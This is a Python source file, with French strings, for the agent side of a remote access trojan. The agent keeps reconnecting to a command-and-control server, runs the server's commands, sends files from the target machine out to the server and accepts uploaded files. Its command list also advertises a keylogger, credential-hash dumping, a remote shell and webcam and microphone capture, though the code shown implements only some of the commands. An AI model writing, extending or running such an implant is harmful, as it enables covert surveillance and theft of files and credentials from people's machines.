from pathlib import Path
import socket
import time
import psutil
from client.config import ADDR, logger
from common.config import DISCONNECT_MESSAGE, FORMAT
from common.protocol import (
    TYPE_ERROR,
    TYPE_FILE,
    TYPE_IMAGE,
    TYPE_TEXT,
    save_file_bytes,
    send_message,
    recv_message,
    read_file_bytes,
)


AGENT_COMMANDS: dict[str, str] = {
    "help": "Affiche la liste des commandes disponibles.",
    "shutdown": "Déconnecte et éteins l'agent",
    "download <chemin>": "Récupère un fichier de la machine cible vers le serveur.",
    "upload <src> <dst>": "Envoie un fichier du serveur vers la machine cible.",
    "shell": "Ouvre un shell interactif (bash sur Linux, cmd sur Windows).",
    "ipconfig": "Affiche la configuration réseau de la machine cible.",
    "screenshot": "Prend une capture d'écran de la machine cible.",
    "search <nom>": "Recherche un fichier sur la machine cible.",
    "hashdump": "Récupère la base SAM (Windows) ou le fichier shadow (Linux).",
    "keylogger": "Enregistre les frappes clavier de la machine cible.",
    "webcam_snapshot": "Prend une photo à l'aide de la webcam.",
    "webcam_stream": "Diffuse en direct le flux vidéo de la webcam.",
    "record_audio <sec>": "Enregistre l'audio à l'aide du microphone.",
}


def main() -> None:
    """fonction main de l'agent"""
    logger.info("lancement de l'agent")
    executive_loop()
    logger.info("fermeture de l'agent")


def get_network_config() -> str:
    """Retourne toutes les interfaces réseau et leurs adresses (Windows & Linux)."""
    lines = []
    for interface, addrs in psutil.net_if_addrs().items():
        lines.append(f"[{interface}]")
        for addr in addrs:
            lines.append(f"  - {addr.family.name} : {addr.address}")
    return "\n".join(lines)


def get_agent_help() -> str:
    """Retourne le texte d'aide formaté des commandes de l'agent."""
    lines = ["=== Commandes disponibles (Agent) ==="]
    for command, description in AGENT_COMMANDS.items():
        lines.append(f"  {command:<20} : {description}")
    return "\n".join(lines)


def connect_agent(retry_delay: int = 20) -> socket.socket:
    """Tente de se connecter au serveur en boucle jusqu'à réussir."""
    while True:
        agent = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            logger.info(f"Tentative de connexion au serveur {ADDR[0]}:{ADDR[1]}...")
            agent.connect(ADDR)
            logger.info("Connecté au serveur !")
            return agent
        except (ConnectionRefusedError, OSError) as err:
            logger.warning(
                f"Serveur inaccessible {err}. Nouvel essai dans {retry_delay}s...",
            )
            agent.close()
            time.sleep(retry_delay)


def executive_loop():
    """fonction qui execute les cmd du serveur"""
    connection = connect_agent()
    while True:
        type_msg, data_msg = recv_message(connection)
        if type_msg == TYPE_TEXT:
            cmd = data_msg.decode(FORMAT).split(" ")
            if cmd[0] == "help":
                send_message(connection, TYPE_TEXT, get_agent_help().encode(FORMAT))
            elif cmd[0] == "shutdown":
                send_message(connection, TYPE_TEXT, DISCONNECT_MESSAGE.encode(FORMAT))
                connection.close()
                break
            elif len(cmd) == 2 and cmd[0] == "download":
                try:
                    chemin = Path(cmd[1])
                    file_data = read_file_bytes(str(chemin))
                    send_message(connection, f"{TYPE_FILE}:download/{chemin.name}", file_data)
                except FileNotFoundError as err:
                    send_message(connection, TYPE_ERROR, f"Erreur:{err}".encode(FORMAT))

            elif len(cmd) == 3 and cmd[0] == "upload":
                src = cmd[1]
                dst = cmd[2]
                send_message(connection, TYPE_TEXT, f"{TYPE_FILE}:{src}:{dst}".encode(FORMAT))
            elif cmd[0] == "ipconfig":
                send_message(connection, TYPE_TEXT, get_network_config().encode(FORMAT))
            elif cmd[0] == "":
                send_message(connection, TYPE_TEXT, "".encode(FORMAT))

            else:
                send_message(
                    connection,
                    TYPE_TEXT,
                    f"Commande inconnue : {' '.join(cmd)} : taper help pour la iste des commande".encode(
                        FORMAT
                    ),
                )
        elif type_msg.startswith(TYPE_FILE):
            save_file_bytes(type_msg.split(":")[1], data_msg)

        elif type_msg == TYPE_IMAGE:
            pass

        else:
            send_message(connection, TYPE_ERROR, "Type du message pas pris en charge".encode(FORMAT))
